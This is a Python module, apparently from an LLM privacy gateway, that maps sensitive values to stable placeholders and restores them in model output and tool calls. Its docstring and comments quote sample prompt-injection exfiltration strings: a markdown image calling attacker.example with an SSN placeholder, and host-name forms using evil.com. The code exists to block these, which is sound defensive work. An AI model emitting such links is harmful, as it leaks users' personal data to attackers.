"""Consistent placeholders for the LLM, and restore on the way back.

The problem with masks: when the model gets ``[PII]`` it cannot do its job.
"Write to [PII] about her tax form" has lost who the letter is for, and two
different people both become ``[PII]``.

Placeholders fix that. Every sensitive value sent to the LLM is replaced by a
typed, numbered, stable placeholder::

    "Alice Lee"            -> <PERSON_1>
    "234-12-1234"          -> <SSN_1>
    "AKIAIOSFODNN7EXAMPLE" -> <AWS_KEY_1>
    "bob@example.com"      -> <EMAIL_1>

Within one run (one conversation) the same value always gets the same
placeholder and different values get different numbers, so the model can
still reason about "who is who". The model writes its answer and its tool
calls with the placeholders, and Taintward swaps them back:

    model answer -> caller (end user)     real values
    model tool call -> any tool           real values first, then the tool's
                                          normal destination gate runs
                                          (internal: reversible token,
                                          external/log/rag: mask, unless the
                                          argument is in the tool's allow list)

The map (placeholder -> real value) is kept in memory for the run only. It is
never sent anywhere and it is cleared when the run ends. For long-lived
conversations it can be backed by a token vault (``taintward.sdk.vault``), keyed by a
conversation id; the vault entries are tagged with a subject so one call to
``forget_conversation()`` erases them.

``PlaceholderMap.find_known`` also lets the redactor redact a value the map
already knows even when the detector misses it in a new context (for example
a bare name in a tool argument), so restoring never lets a known value slip
past the gate.

Placeholders inside a link or image address are not restored (gap G1 in
docs/threat-model.md): an injected ``![x](https://attacker.example/?d=<SSN_1>)``
would otherwise become an image request that carries the real SSN as soon
as the answer is rendered as markdown or HTML. They stay as placeholders and
are reported as ``blocked``. ``restore_in_urls=True`` (or
``TAINTWARD_RESTORE_IN_URLS=1``) turns the check off.
"""

from __future__ import annotations

import contextlib
import contextvars
import hashlib
import hmac
import json
import logging
import re
import string
import threading
import unicodedata
from typing import Any, Iterator, Mapping

from taintward.core.doe import Sensitivity

# <PERSON_1>, < PERSON_1 >, <person_1>, &lt;PERSON_1&gt; (HTML-escaped)
PLACEHOLDER_RE = re.compile(
    r"(?:<|&lt;)\s*([A-Za-z][A-Za-z0-9_]*?)_(\d{1,6})\s*(?:>|&gt;)"
)

# Tolerant restore: forms real models write instead of <PERSON_1>. Measured
# with bench/placeholders (see docs/placeholders-eval.md). Three shapes:
#
#   bracketed  [PERSON_1] {PERSON_1} {{PERSON_1}} (PERSON_1) <Person 1>
#              <PERSON-1> \<PERSON\_1\> «PERSON_1» ＜PERSON_1＞ 【PERSON_1】
#   bare       PERSON_1, Person_1, PERSON\_1 (markdown escaped)
#   spaced     Person 1, PERSON 1, Person-1 (only when unambiguous, see
#              PlaceholderMap._spaced_ok)
#
# A form is restored only when it names a placeholder that is in this run's
# map, so text like "[Step 1]" or "Table 2" is never touched.
# Any letters, also full-width and CJK: models translate labels ("<名前_1>").
_WORD = r"[^\W\d_][^\W_]*"
_SEP = r"(?:\\?[_＿]|[ \-])"
_OPEN = r"\\?(?:<|&lt;|\{\{|\[\[|\[|\{|\(|«|‹|〈|《|＜|【|「|『)"
_CLOSE = r"\\?(?:>|&gt;|\}\}|\]\]|\]|\}|\)|»|›|〉|》|＞|】|」|』)"
_TOLERANT_RE = re.compile(
    r"(?P<exact>(?:<|&lt;)\s*(?P<elabel>[A-Za-z][A-Za-z0-9_]*?)_(?P<enum>\d{1,6})\s*(?:>|&gt;))"
    rf"|(?P<open>{_OPEN})[ \t]*(?P<blabel>{_WORD}(?:{_SEP}{_WORD})*?){_SEP}?"
    rf"(?P<bnum>\d{{1,6}})[ \t]*{_CLOSE}"
    rf"|(?<![\w\\])(?P<ulabel>{_WORD}(?:\\?[_＿]{_WORD})*?)\\?[_＿](?P<unum>\d{{1,6}})(?!\w)"
    rf"|(?<![\w\\])(?P<slabel>[A-Za-z]+)[ \-](?P<snum>\d{{1,3}})(?![\w])(?![.,]\d)"
)
# The exact form <PERSON_1> on its own (what the redactor writes).
_EXACT_RE = re.compile(r"(?:<|&lt;)\s*[A-Za-z][A-Za-z0-9_]*?_\d{1,6}\s*(?:>|&gt;)")
# A bare form glued to a word before or after it ("EXAMPLEPERSON_1",
# "PERSON_1ghp_..."), see reserve().
_GLUED_RE = re.compile(r"([^\W\d_][^\W\d]{0,39})\\?[_＿](\d{1,6})")
# <PERSON> with no number: the model dropped the number (never restored).
_NUMBERLESS_RE = re.compile(r"(?:<|&lt;|\[)\s*([A-Za-z][A-Za-z_]*)\s*(?:>|&gt;|\])")

# Other names models use for a label, mostly from translating the
# placeholder. Used only for the bracketed and bare forms, and only when the
# alias is not itself a label in the map.
_ALIASES = {
    "NAME": "PERSON", "PERSONA": "PERSON", "PERSONNE": "PERSON", "PERSONE": "PERSON",
    "PERSOON": "PERSON", "NOMBRE": "PERSON", "NOM": "PERSON",
    "MAIL": "EMAIL", "E_MAIL": "EMAIL", "CORREO": "EMAIL", "COURRIEL": "EMAIL",
    "TELEFONO": "PHONE", "TELEFON": "PHONE", "TELEPHONE": "PHONE", "TEL": "PHONE",
    "SOZIALVERSICHERUNGSNUMMER": "SSN",
    "TARJETA": "CARD", "CARTE": "CARD", "KARTE": "CARD", "CREDIT_CARD": "CARD",
    # Japanese / Chinese
    "名前": "PERSON", "氏名": "PERSON", "姓名": "PERSON", "名字": "PERSON", "人物": "PERSON",
    "メールアドレス": "EMAIL", "メール": "EMAIL", "电子邮件": "EMAIL", "邮箱": "EMAIL",
    "電話番号": "PHONE", "电话": "PHONE", "电话号码": "PHONE",
}

# Detector entity type -> short placeholder label.
_LABELS = {
    "PERSON": "PERSON",
    "US_SSN": "SSN",
    "USA_SSN": "SSN",
    "EMAIL_ADDRESS": "EMAIL",
    "PHONE_NUMBER": "PHONE",
    "AWS_ACCESS_KEY": "AWS_KEY",
    "GITHUB_TOKEN": "GITHUB_TOKEN",
    "GENERIC_API_KEY": "API_KEY",
    "CREDIT_CARD": "CARD",
    "IBAN_CODE": "IBAN",
    "IP_ADDRESS": "IP",
    "US_BANK_NUMBER": "BANK_ACCOUNT",
    "US_DRIVER_LICENSE": "DRIVER_LICENSE",
    "US_PASSPORT": "PASSPORT",
    "LOCATION": "LOCATION",
    "DATE_TIME": "DATE",
    "URL": "URL",
    "ORGANIZATION": "ORG",
    "IN_AADHAAR": "AADHAAR",
    "IN_PAN": "PAN",
    "OVERSIZE_VALUE": "TOO_LARGE",
    "UNSCANNED_VALUE": "UNSCANNED",
}

# Labels that look like Taintward placeholders even when this map does not
# have them: an unknown <PHONE_1> is worth a warning, an unknown [Step 1] is not.
_VOCAB = frozenset(set(_LABELS.values()) | set(_ALIASES) | {"SECRET", "PII"})

_LABEL_SAFE = re.compile(r"[^A-Z0-9]+")

# Known values shorter than this are not force-redacted by find_known: a two
# letter value would match inside too many unrelated words.
_MIN_KNOWN_LEN = 3
# Every place where a known value may start: not inside a word.
_KNOWN_AT = re.compile(rf"(?<![0-9A-Za-z])(?=(.{{{_MIN_KNOWN_LEN}}}))", re.DOTALL)
_ALNUM = frozenset(string.digits + string.ascii_letters)

# Link and image addresses (gap G1). A placeholder is inside one when
# * the word it is part of starts a URL (a scheme, "www.", or a host written
#   as "//host", "\\\\host" or "/\\host"),
# * its line is a markdown reference definition ("[1]: ..."),
# * it sits in a markdown link target or an HTML URL attribute that is still
#   open. Those may hold spaces and may start on the next line, so the check
#   looks back over the paragraph, not only the line,
# * the word before it holds a bare host and a path or query
#   ("attacker.example/<SSN_1>"): chat apps turn such text into a link and
#   often fetch it for a preview,
# * it is glued to the host part of a word after it ("<SSN_1>.attacker.example",
#   "<SSN_1>-x.evil.com", "<SSN_1>@evil.com"): the value would become part
#   of a host name, which a DNS lookup of that name sends out.
_URL_START = re.compile(
    r"(?i)[a-z][a-z0-9+.\-]*://|\bwww\.|(?<![a-z])(?:mailto|data):"
    r"""|(?:^|[=<("'\[])[/\\]{2}(?=[^\s/\\])""")
_URL_ATTR = re.compile(
    r"""(?i)\b(?:href|src|srcset|action|formaction|poster|background|cite|ping|data)"""
    r"""\s*=\s*(["']?)""")
_REF_DEF = re.compile(r"[ \t]{0,3}\[[^\]\n]+\]:[ \t]")
_BARE_HOST = re.compile(
    r"(?<![\w@.\-])(?:[a-z0-9](?:[a-z0-9\-]*[a-z0-9])?\.)+[a-z]{2,63}\.?(?::\d{1,5})?[/?#]",
    re.I)
# What may follow a placeholder that is part of a host name.
_HOST_AFTER = re.compile(r"[a-z0-9\-]*[.@][a-z0-9]", re.I)
# A tail that may still become _HOST_AFTER (a stream holds it back).
_HOST_AFTER_PARTIAL = re.compile(r"[a-z0-9\-]*[.@]?", re.I)
# Longest host name: a placeholder followed by this much host text is held.
_HOST_HOLD = 256
_BLANK_LINE = re.compile(r"\n[ \t]*\n")
_URL_LOOKBACK = 2000


def restore_in_urls_default() -> bool:
    from taintward.sdk.envflags import env_flag
    return env_flag("TAINTWARD_RESTORE_IN_URLS", False)


def in_url(text: str, pos: int, end: int | None = None) -> bool:
    """Is position ``pos`` of ``text`` inside a link or image address? ``end``
    is where the placeholder that starts at ``pos`` ends: the text after it
    is checked too (part of a host name)."""
    if end is not None and _HOST_AFTER.match(text, end):
        return True
    head = text[max(0, pos - _URL_LOOKBACK):pos]
    line = head[head.rfind("\n") + 1:]
    word = line[max(line.rfind(" "), line.rfind("\t")) + 1:]
    if _URL_START.search(word) or _REF_DEF.match(line) or _BARE_HOST.search(word):
        return True
    # The paragraph so far: a blank line ends a link target or an HTML tag.
    para = head
    for blank in _BLANK_LINE.finditer(head):
        para = head[blank.end():]
    i = para.rfind("](")
    if i >= 0 and ")" not in para[i + 2:]:
        return True
    attr = None
    for attr in _URL_ATTR.finditer(para):
        pass
    if attr is None:
        return False
    rest = para[attr.end():]
    if attr.group(1):
        return attr.group(1) not in rest
    # No quote (src=//host/x): only inside an open tag, up to the next space.
    tag = para.rfind("<", 0, attr.start())
    return (tag >= 0 and para[tag + 1:tag + 2].isalpha() and ">" not in para[tag:attr.start()]
            and not re.search(r"[\s>]", rest))


def label_for(entity_type: str | None, sensitivity: Sensitivity) -> str:
    """Placeholder label for a detector entity type, e.g. US_SSN -> SSN."""
    if entity_type and entity_type in _LABELS:
        return _LABELS[entity_type]
    if entity_type:
        safe = _LABEL_SAFE.sub("_", entity_type.upper()).strip("_")
        if safe:
            return safe
    return "SECRET" if sensitivity == Sensitivity.SECRET else "PII"


class KnownSpan:
    """A detection-shaped span for a value the map already knows."""

    __slots__ = ("entity_type", "start", "end", "score", "sensitivity")

    def __init__(self, entity_type: str, start: int, end: int, sensitivity: Sensitivity):
        self.entity_type = entity_type
        self.start = start
        self.end = end
        self.score = 1.0
        self.sensitivity = sensitivity

    @property
    def is_sensitive(self) -> bool:
        return self.sensitivity.is_sensitive

    def __repr__(self) -> str:  # pragma: no cover
        return f"KnownSpan({self.entity_type}, {self.start}:{self.end})"


class _Entry:
    __slots__ = ("value", "entity_type", "sensitivity")

    def __init__(self, value: str, entity_type: str, sensitivity: Sensitivity):
        self.value = value
        self.entity_type = entity_type
        self.sensitivity = sensitivity


class PlaceholderMap:
    """Placeholder <-> real value map for one run (one conversation).

    vault: optional ``taintward.sdk.vault`` backend for long-lived conversations. Only
        the public vault API is used (put/get/delete/forget_subject).
    conversation_id: required with ``vault``; names the conversation whose
        placeholders are stored. It is stored only as a keyed hash.
    ttl: lifetime in seconds of vault entries.
    index_key: secret key for the keyed hashes used in vault keys. Default is
        derived from the FPE key (``taintward.sdk.redact.get_redactor().key``), so vault
        keys do not reveal values or conversation ids.
    restore_in_urls: also restore placeholders inside link and image
        addresses. Default False (``TAINTWARD_RESTORE_IN_URLS``), see gap G1.

    Thread safe: frameworks run tools in threads that share the run's map.
    """

    def __init__(self, *, vault: Any = None, conversation_id: str | None = None,
                 ttl: float | None = None, index_key: bytes | None = None,
                 tolerant: bool = True, restore_in_urls: bool | None = None) -> None:
        if vault is not None and not conversation_id:
            raise ValueError("a vault-backed PlaceholderMap needs a conversation_id")
        self._lock = threading.RLock()
        self._by_value: dict[str, str] = {}
        self._by_placeholder: dict[str, _Entry] = {}
        self._counts: dict[str, int] = {}
        # Placeholder names that were already in the input text (a document
        # about <SSN_1>): never given to a value, so restore leaves them as
        # they are. See reserve().
        self._reserved: set[str] = set()
        # The first characters of the known values -> the lengths of the values
        # that start with them, longest first. See find_known().
        self._known: dict[str, tuple[int, ...]] = {}
        self._labels: set[str] = set()  # PERSON, SSN, ... of the placeholders so far
        self._vault = vault
        self.tolerant = tolerant
        self.restore_in_urls = (restore_in_urls_default() if restore_in_urls is None
                                else restore_in_urls)
        self.conversation_id = conversation_id
        self.ttl = ttl
        if vault is not None:
            if index_key is None:
                from taintward.sdk.redact import get_redactor
                index_key = hmac.new(bytes.fromhex(get_redactor().key),
                                     b"taintward-placeholder-index-v1", hashlib.sha256).digest()
            self._index_key = index_key
            conv = self._hash(conversation_id or "")[:24]
            self._prefix = f"taintward-ph:{conv}:"
            self.subject: str | None = f"taintward-conversation:{conversation_id}"
        else:
            self._index_key = b""
            self._prefix = ""
            self.subject = None

    # --- vault helpers -----------------------------------------------------

    def _hash(self, s: str) -> str:
        return hmac.new(self._index_key, s.encode(), hashlib.sha256).hexdigest()

    def _vput(self, key: str, value: str) -> None:
        self._vault.put(self._prefix + key, value, ttl=self.ttl, subject=self.subject)

    def _vget(self, key: str) -> str | None:
        return self._vault.get(self._prefix + key)

    def _load(self, placeholder: str) -> _Entry | None:
        """Read one placeholder entry from the vault into memory."""
        raw = self._vget("p:" + placeholder)
        if raw is None:
            return None
        try:
            rec = json.loads(raw)
            entry = _Entry(rec["v"], rec.get("t", ""), Sensitivity(rec.get("s", "pii")))
        except (ValueError, KeyError, TypeError):
            return None
        self._remember(placeholder, entry)
        return entry

    def _remember(self, placeholder: str, entry: _Entry) -> None:
        self._by_placeholder[placeholder] = entry
        self._labels.add(placeholder[1:-1].rsplit("_", 1)[0])
        self._by_value.setdefault(entry.value, placeholder)
        n, start = len(entry.value), entry.value[:_MIN_KNOWN_LEN]
        if n >= _MIN_KNOWN_LEN and n not in self._known.get(start, ()):
            # A new tuple, not a change in place: find_known takes no lock.
            self._known[start] = tuple(sorted((*self._known.get(start, ()), n), reverse=True))

    # --- public API --------------------------------------------------------

    def placeholder_for(self, value: str, entity_type: str | None = None,
                        sensitivity: Sensitivity = Sensitivity.PII) -> str:
        """The stable placeholder for ``value``; a new one if it is unseen."""
        with self._lock:
            ph = self._by_value.get(value)
            if ph is not None:
                return ph
            if self._vault is not None:
                ph = self._vget("i:" + self._hash(value))
                if ph is not None and self._load(ph) is not None:
                    return ph
            label = label_for(entity_type, sensitivity)
            n = self._counts.get(label)
            if n is None and self._vault is not None:
                try:
                    n = int(self._vget("n:" + label) or 0)
                except ValueError:
                    n = 0
            n = (n or 0) + 1
            ph = f"<{label}_{n}>"
            while ph in self._by_placeholder or ph in self._reserved:  # never reuse a number
                n += 1
                ph = f"<{label}_{n}>"
            self._counts[label] = n
            entry = _Entry(value, entity_type or "", sensitivity)
            self._remember(ph, entry)
            if self._vault is not None:
                self._vput("p:" + ph, json.dumps(
                    {"v": value, "t": entity_type or "", "s": sensitivity.value}))
                self._vput("i:" + self._hash(value), ph)
                self._vput("n:" + label, str(n))
            return ph

    def reserve(self, value: Any) -> None:
        """Mark the placeholder names already written in ``value`` (input
        text, before it is redacted) as taken.

        Without this, a text holding a literal ``<SSN_1>`` next to a real SSN
        gave the SSN that same name, and restore turned both into the SSN.
        A name the map already gave to a value is left as it is."""
        found = set()
        for s in _strings_and_json(value):
            for m in _TOLERANT_RE.finditer(s):
                if m.group("exact"):
                    label, num = m.group("elabel"), m.group("enum")
                elif m.group("blabel"):
                    label, num = m.group("blabel"), m.group("bnum")
                elif m.group("ulabel"):
                    label, num = m.group("ulabel"), m.group("unum")
                else:
                    continue  # "Person 1": only restored when unambiguous
                found.add(f"<{_norm_label(label)}_{int(num)}>")
            # "EXAMPLEPERSON_1", "PERSON_1ghp_...": a bare form glued to a
            # word is not one, but becomes one when that word is redacted.
            # Reserve every label the letters may end with, and every number
            # the digits may start with.
            for m in _GLUED_RE.finditer(s):
                run, digits = m.group(1), m.group(2)
                for i in range(len(run)):
                    label = _norm_label(run[i:])
                    if label and label[0].isalpha():
                        found.update(f"<{label}_{int(digits[:k])}>"
                                     for k in range(1, len(digits) + 1))
        if found:
            with self._lock:
                self._reserved |= found - self._by_placeholder.keys()

    def lookup(self, placeholder: str) -> str | None:
        """Real value for a placeholder (any spacing/case variant), or None."""
        m = PLACEHOLDER_RE.fullmatch(placeholder.strip())
        if not m:
            return None
        entry = self._entry(_canonical(m))
        return entry.value if entry else None

    def _entry(self, canonical: str) -> _Entry | None:
        with self._lock:
            entry = self._by_placeholder.get(canonical)
            if entry is None and self._vault is not None:
                entry = self._load(canonical)
            return entry

    def find_known(self, text: str) -> list[KnownSpan]:
        """Spans of values this map already knows, found by exact match.

        Used together with the detector so a known value is redacted even
        where the detector would miss it (for example a bare name). Whole
        words only, and the longest value where several start.

        The time depends on the text, not on how many values are known: this
        runs on every string of a payload while the map grows."""
        out: list[KnownSpan] = []
        if not self._known:
            return out
        end = 0
        for m in _KNOWN_AT.finditer(text):
            lengths = self._known.get(m[1])
            start = m.start()
            if lengths is None or start < end:
                continue
            for n in lengths:
                stop = start + n
                if stop > len(text) or text[stop:stop + 1] in _ALNUM:
                    continue
                e = self._by_placeholder.get(self._by_value.get(text[start:stop], ""))
                if e is not None:
                    out.append(KnownSpan(e.entity_type, start, stop, e.sensitivity))
                    end = stop
                    break
        return out

    def restore_text(self, text: str, before: str = "", *, spaced: bool = True) -> str:
        """Swap every known placeholder in ``text`` for its real value.

        Unknown placeholders (for example ones the model invented) are left as
        they are, and so are placeholders inside a link or image address
        (unless ``restore_in_urls``). A string that is a JSON object or array
        (tool call arguments) is restored inside the parsed JSON, so a real
        value with a quote or backslash stays valid JSON.

        ``before``: text that came before ``text`` (earlier stream chunks),
        used only to see whether a placeholder continues a link address.
        ``spaced=False``: do not restore "Person 1" style forms (a streamed
        answer, where the rest of the text is not known yet)."""
        return self._restore_text(text, before, spaced=spaced)

    def restore_json_fragment(self, text: str, before: str = "") -> str:
        """Like ``restore_text``, for text that sits inside a JSON document
        that is not complete yet (a streamed piece of tool call arguments):
        the real value is JSON-escaped, so the arguments stay valid JSON."""
        return self._replace_forms(text, _json_inner, before, spaced=False, in_json=True)

    def _restore_text(self, text: str, before: str, *, spaced: bool) -> str:
        if not isinstance(text, str) or not text:
            return text
        # JSON first: tool call arguments from some servers (Ollama) escape
        # "<" as \u003c, so the raw string has no "<PERSON_1>" in it.
        if text.lstrip()[:1] in ("{", "[") and ("\\u003c" in text or self._might_have(text)):
            try:
                parsed = json.loads(text)
            except ValueError:
                parsed = None
            if isinstance(parsed, (dict, list)):
                restored = self.restore(parsed)
                if restored == parsed:
                    return text  # nothing to restore: keep the original string
                return json.dumps(restored, ensure_ascii=False)
        return self._replace_forms(text, _plain, before, spaced=spaced)

    def _replace_forms(self, text: str, encode, before: str, *, spaced: bool,
                       in_json: bool = False) -> str:
        """Replace the placeholder forms in ``text`` with ``encode(value)``.

        ``spaced``: also restore "Person 1" style forms. That needs the
        whole answer (see ``_spaced_ok``), so stream pieces never do it.
        ``in_json``: ``text`` is part of a JSON document, so the link check
        looks only at the JSON string the placeholder is in."""
        if not isinstance(text, str) or not text or not self._might_have(text):
            return text
        tail = before[-2000:]
        # A piece that starts inside a word (a stream cut a very long word):
        # a bare PERSON_1 at its start is not a word of its own.
        glued = bool(tail) and (tail[-1].isalnum() or tail[-1] in "_\\")

        def blocked(m: re.Match) -> bool:
            if self.restore_in_urls:
                return False
            full, pos, end = tail + text, len(tail) + m.start(), len(tail) + m.end()
            if in_json:
                start = _json_string_start(full, pos)
                return in_url(full[start:], pos - start, end - start)
            return in_url(full, pos, end)

        if not self.tolerant:
            def sub(m: re.Match) -> str:
                entry = self._entry(_canonical(m))
                return encode(entry.value) if entry and not blocked(m) else m.group(0)

            return PLACEHOLDER_RE.sub(sub, text)

        ok = self._spaced_ok(text) if spaced else {}

        def tolerant_sub(m: re.Match) -> str:
            if glued and m.start() == 0 and (m.group("ulabel") or m.group("slabel")):
                return m.group(0)
            value = self._classify(m, ok)[0]
            if value is None or blocked(m):
                return m.group(0)
            if (m.group("open") or "")[:1] == "\\" and _EXACT_RE.fullmatch(m.group(0), 1):
                # "\<SSN_1>": the backslash was in the text before the value
                # ("C:\Users\<PERSON_1>"), not a markdown escape, which also
                # escapes the "_" or the ">". Keep it.
                return "\\" + encode(value)
            return encode(value)

        return _TOLERANT_RE.sub(tolerant_sub, text)

    def _might_have(self, text: str) -> bool:
        pattern = _TOLERANT_RE if self.tolerant else PLACEHOLDER_RE
        return pattern.search(text) is not None

    # --- tolerant restore --------------------------------------------------

    def _resolve(self, label: str, num: str, *, alias: bool) -> _Entry | None:
        try:
            n = int(num)
        except ValueError:
            return None
        entry = self._entry(f"<{label}_{n}>")
        if entry is None and alias and label in _ALIASES and label not in self._labels:
            entry = self._entry(f"<{_ALIASES[label]}_{n}>")
        return entry

    def _spaced_ok(self, text: str) -> dict[str, bool]:
        """Per label: may "Person 1" style forms be restored in this text?

        Only when the model never wrote that label as a real placeholder in
        the same text (then "Person 1" is more likely a list number) and every
        "Person N" it wrote is a placeholder of this map."""
        seen: dict[str, bool] = {}
        proper: set[str] = set()
        for m in _TOLERANT_RE.finditer(text):
            if m.group("slabel"):
                label = m.group("slabel").upper()
                known = self._entry(f"<{label}_{int(m.group('snum'))}>") is not None
                seen[label] = seen.get(label, True) and known
            else:
                raw = m.group("elabel") or m.group("blabel") or m.group("ulabel")
                proper.add(_norm_label(raw))
        return {k: ok and k not in proper for k, ok in seen.items()}

    def _classify(self, m: re.Match, spaced: dict[str, bool]) -> tuple[str | None, str]:
        """(real value or None, kind) for one match of _TOLERANT_RE.

        kind: exact, repaired (a rewritten form that was restored), lost (a
        known placeholder in a form that is not safe to restore), unknown (a
        placeholder that is not in the map), or ignore (ordinary text)."""
        if m.group("exact"):
            label, num = m.group("elabel").upper(), m.group("enum")
            entry = self._entry(f"<{label}_{int(num)}>")
            if entry is not None:
                return entry.value, "exact"
            entry = self._resolve(_norm_label(label), num, alias=True)
            if entry is not None:
                return entry.value, "repaired"
            return None, self._unknown_kind(_norm_label(label))
        if m.group("blabel"):
            label = _norm_label(m.group("blabel"))
            entry = self._resolve(label, m.group("bnum"), alias=True)
            if entry is not None:
                return entry.value, "repaired"
            return None, self._unknown_kind(label)
        if m.group("ulabel"):
            raw = m.group("ulabel").replace("\\", "")
            label = _norm_label(raw)
            entry = self._resolve(label, m.group("unum"), alias=True)
            letters = re.sub(r"[^A-Za-z]", "", raw)
            if letters.isupper() or raw.replace("_", " ").istitle():
                if entry is not None:
                    return entry.value, "repaired"
                return None, self._unknown_kind(label)
            # person_1: could be a variable name in code; never restored.
            return None, "lost" if entry is not None else "ignore"
        raw = m.group("slabel")
        label = raw.upper()
        if not (raw.isupper() or raw.istitle()):
            return None, "ignore"
        entry = self._entry(f"<{label}_{int(m.group('snum'))}>")
        if entry is None:
            return None, "ignore"  # "Step 1", "Person 3" in a numbered list
        if spaced.get(label):
            return entry.value, "repaired"
        return None, "lost"

    def _unknown_kind(self, label: str) -> str:
        if label in self._labels or label in _VOCAB:
            return "unknown"
        return "ignore"

    def diagnose(self, text: str, *, spaced: bool = True) -> dict[str, list[str]]:
        """What restoring ``text`` (a model answer, before restore) will do.

        ``spaced=False`` for a streamed answer: stream pieces never restore
        "Person 1" style forms, so they count as ``lost``.

        Returns lists of placeholder forms (never values):

        * ``repaired``: rewritten forms that tolerant restore fixes,
          for example ``[PERSON_1]`` or ``Person 1``.
        * ``lost``: forms that point at a known placeholder but are not safe
          to restore (``<PERSON>`` with no number, ``person_1`` in lower case,
          ``Person 1`` next to a real ``<PERSON_2>``). The caller gets this
          text as the model wrote it.
        * ``unknown``: placeholders that are not in the map, for example an
          invented ``<PERSON_3>``.
        * ``blocked``: known placeholders inside a link or image address,
          left as placeholders on purpose (gap G1).
        """
        out: dict[str, list[str]] = {"repaired": [], "lost": [], "unknown": [], "blocked": []}
        if not isinstance(text, str) or not text:
            return out
        if text.lstrip()[:1] in ("{", "[") and self._might_have(text):
            try:  # tool call arguments: check each string, as restore_text does
                parsed = json.loads(text)
            except ValueError:
                parsed = None
            if isinstance(parsed, (dict, list)):
                for v in _strings(parsed):
                    for k, found in self.diagnose(v, spaced=spaced).items():
                        out[k].extend(found)
                return out
        if not self.tolerant:
            for m in PLACEHOLDER_RE.finditer(text):
                if self._entry(_canonical(m)) is None:
                    label = _norm_label(m.group(1))
                    if self._unknown_kind(label) == "unknown":
                        out["unknown"].append(m.group(0))
                elif not self.restore_in_urls and in_url(text, m.start(), m.end()):
                    out["blocked"].append(m.group(0))
        else:
            ok = self._spaced_ok(text) if spaced else {}
            for m in _TOLERANT_RE.finditer(text):
                value, kind = self._classify(m, ok)
                if value is not None and not self.restore_in_urls and in_url(text, m.start(), m.end()):
                    kind = "blocked"
                if kind in out:
                    out[kind].append(m.group(0).strip())
        for m in _NUMBERLESS_RE.finditer(text):
            if _norm_label(m.group(1)) in self._labels:
                out["lost"].append(m.group(0))
        return out

    def restore(self, value: Any) -> Any:
        """Restore placeholders in a str / dict / list / tuple (a new object)."""
        if isinstance(value, str):
            return self.restore_text(value)
        if isinstance(value, Mapping):
            return {k: self.restore(v) for k, v in value.items()}
        if isinstance(value, list):
            return [self.restore(v) for v in value]
        if isinstance(value, tuple):
            return tuple(self.restore(v) for v in value)
        return value

    def restore_inplace(self, obj: Any, _depth: int = 0) -> Any:
        """Restore placeholders inside a provider response object.

        Dicts and lists are changed in place, pydantic models (OpenAI and
        Anthropic SDK responses) get their fields set. Returns the object, or
        a new value for str/tuple."""
        if _depth > 64:
            return obj
        if isinstance(obj, str):
            return self.restore_text(obj)
        if isinstance(obj, dict):
            for k, v in list(obj.items()):
                new = self.restore_inplace(v, _depth + 1)
                if new is not v:
                    obj[k] = new
            return obj
        if isinstance(obj, list):
            for i, v in enumerate(obj):
                new = self.restore_inplace(v, _depth + 1)
                if new is not v:
                    obj[i] = new
            return obj
        if isinstance(obj, tuple):
            return tuple(self.restore_inplace(v, _depth + 1) for v in obj)
        if hasattr(type(obj), "model_fields"):  # pydantic v2 model
            fields = dict(getattr(obj, "__dict__", {}))
            extra = getattr(obj, "__pydantic_extra__", None) or {}
            for name, v in list(fields.items()) + list(extra.items()):
                new = self.restore_inplace(v, _depth + 1)
                if new is not v:
                    try:
                        setattr(obj, name, new)
                    except Exception:
                        try:
                            object.__setattr__(obj, name, new)
                        except Exception:
                            pass
        return obj

    def placeholders(self) -> list[str]:
        """The placeholders issued so far (never the values)."""
        with self._lock:
            return list(self._by_placeholder)

    def __len__(self) -> int:
        return len(self._by_placeholder)

    def __contains__(self, placeholder: object) -> bool:
        return isinstance(placeholder, str) and self.lookup(placeholder) is not None

    def clear(self) -> None:
        """Drop the in-memory map (vault entries, if any, are kept)."""
        with self._lock:
            self._by_value.clear()
            self._by_placeholder.clear()
            self._counts.clear()
            self._reserved.clear()
            self._known.clear()
            self._labels.clear()

    def forget_conversation(self) -> int:
        """Erase this conversation's placeholders from memory and the vault."""
        self.clear()
        if self._vault is None or self.subject is None:
            return 0
        return self._vault.forget_subject(self.subject)

    def __repr__(self) -> str:  # never print values
        return f"PlaceholderMap({len(self)} placeholders)"


def _plain(value: str) -> str:
    return value


def _json_string_start(s: str, pos: int) -> int:
    """Where the JSON string that holds position ``pos`` starts (after its
    opening quote); 0 when there is no quote before ``pos``."""
    i = s.rfind('"', 0, pos)
    while i >= 0:
        j = i
        while j > 0 and s[j - 1] == "\\":
            j -= 1
        if (i - j) % 2 == 0:  # not an escaped quote
            return i + 1
        i = s.rfind('"', 0, i)
    return 0


def _json_inner(value: str) -> str:
    """``value`` as it is written inside a JSON string (without the quotes)."""
    return json.dumps(value, ensure_ascii=False)[1:-1]


class StreamRestorer:
    """Restores one streamed text (an answer, or one tool call's arguments)
    piece by piece, so a placeholder split across chunks is restored whole.

    ``push(delta)`` returns the text that is safe to emit now: it holds back
    a tail that may be the start of a placeholder (``"<SS"``, ``"[PERSON"``,
    a word that may become ``PERSON_1``), at most ``max_hold`` characters.
    ``flush()`` returns the rest at the end of the stream.

    ``mode="json"`` is for pieces of a JSON document (streamed tool call
    arguments): the real value is JSON-escaped. "Person 1" style forms are
    not restored in a stream (that needs the whole answer)."""

    def __init__(self, pmap: PlaceholderMap, mode: str = "text", max_hold: int = 64) -> None:
        if mode not in ("text", "json"):
            raise ValueError(f"mode must be 'text' or 'json', not {mode!r}")
        self.pmap = pmap
        self.mode = mode
        self.max_hold = max_hold
        self._pending = ""
        # The text already emitted (as the model wrote it, last part only):
        # tells whether a placeholder in the next piece continues a link
        # address (gap G1).
        self._seen = ""

    @property
    def holding(self) -> bool:
        """True when ``flush`` would return text."""
        return bool(self._pending)

    def push(self, delta: str) -> str:
        if not delta:
            return ""
        self._pending += delta
        cut = _hold_from(self._pending, self.max_hold)
        ready, self._pending = self._pending[:cut], self._pending[cut:]
        return self._apply(ready)

    def flush(self) -> str:
        rest, self._pending = self._pending, ""
        return self._apply(rest)

    def _apply(self, piece: str) -> str:
        if not piece:
            return piece
        before = self._seen
        self._seen = (self._seen + piece)[-2000:]
        if self.mode == "json":
            return self.pmap.restore_json_fragment(piece, before)
        return self.pmap.restore_text(piece, before, spaced=False)


# The start of a placeholder that is not finished yet: "<", "&lt", "<SSN",
# "<SSN_1", "[PERSON", "{{EMAIL_1" ... (the same rules as the TypeScript SDK)
_PARTIAL_ENTITY = re.compile(r"&(?:l|lt|lt;?)?")
_PARTIAL = re.compile(rf"(?:{_OPEN})?[ \t]*[\w \-\\＿]*(?:&|&g|&gt)?")
# "{{PERSON_1}" or "[[PERSON_1]": the second closing bracket may still come.
